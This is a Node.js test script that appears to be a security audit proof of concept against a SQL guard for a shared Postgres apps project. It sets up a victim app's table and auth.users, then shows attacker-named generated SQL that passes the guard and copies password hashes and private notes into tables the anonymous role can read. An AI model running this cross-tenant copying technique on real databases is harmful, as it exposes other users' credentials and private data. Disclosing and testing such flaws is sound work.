const { Client } = require('/pg/node_modules/pg');
const { assertSafeGeneratedSql, applyStatementsIdempotently } = require('/work/sql-guard.js');
const admin = 'postgres://postgres:auditpw@audit-pg:5432/postgres';
(async () => {
  let c; for (let i = 0; i < 30; i++) { try { c = new Client({ connectionString: admin }); await c.connect(); break; } catch { await new Promise(r => setTimeout(r, 1000)); } }
  // Minimal stand-in for the shared apps project: auth.users, another app's table, roles shaped like EVD-0013.
  await c.query(`create schema auth; create table auth.users (id uuid primary key default gen_random_uuid(), email text, encrypted_password text);
    insert into auth.users (email, encrypted_password) values ('enduser-of-another-app@example.test', '$2a$10$fakehashfakehashfakehash');
    create function auth.uid() returns uuid language sql as 'select null::uuid';
    create role anon nologin; create role gen login password 'genpw' bypassrls; grant usage on schema auth to gen; grant select on auth.users to gen; grant create, usage on schema public to gen;
    grant usage on schema public to anon; alter default privileges for role gen in schema public grant all on tables to anon;
    create table public.proj_victim__notes (id int, user_id uuid, body text); alter table public.proj_victim__notes enable row level security;
    create policy "owner select" on public.proj_victim__notes for select using (auth.uid() = user_id);
    insert into public.proj_victim__notes values (1, gen_random_uuid(), 'private note of another customer''s user'); grant select on public.proj_victim__notes to gen, anon;`);
  await c.end();
  const P = 'proj_attacker';
  const sql = `create table ${P}__u (email, pw) as select email, encrypted_password from auth.users;
    alter table ${P}__u enable row level security; create policy "p" on ${P}__u for select using (true);
    create table ${P}__c (body) as select body from public.proj_victim__notes;
    alter table ${P}__c enable row level security; create policy "p" on ${P}__c for select using (true);`;
  console.log('guard verdict: accepted,', assertSafeGeneratedSql(sql, P), 'statements');
  const g = new Client({ connectionString: 'postgres://gen:genpw@audit-pg:5432/postgres' }); await g.connect();
  console.log('apply result:', JSON.stringify(await applyStatementsIdempotently(g, sql))); await g.end();
  const a = new Client({ connectionString: admin }); await a.connect(); await a.query('set role anon');
  console.log('as anon, own-policy table of victim app  :', JSON.stringify((await a.query('select count(*)::int n from public.proj_victim__notes')).rows[0]));
  console.log('as anon, copied auth.users rows          :', JSON.stringify((await a.query(`select count(*)::int n, bool_and(pw is not null) has_hash from public.${P}__u`)).rows[0]));
  console.log('as anon, copied rows of the victim table :', JSON.stringify((await a.query(`select count(*)::int n from public.${P}__c`)).rows[0]));
  await a.end();
})().catch(e => { console.log('TEST_ERROR', e.message); process.exit(1); });
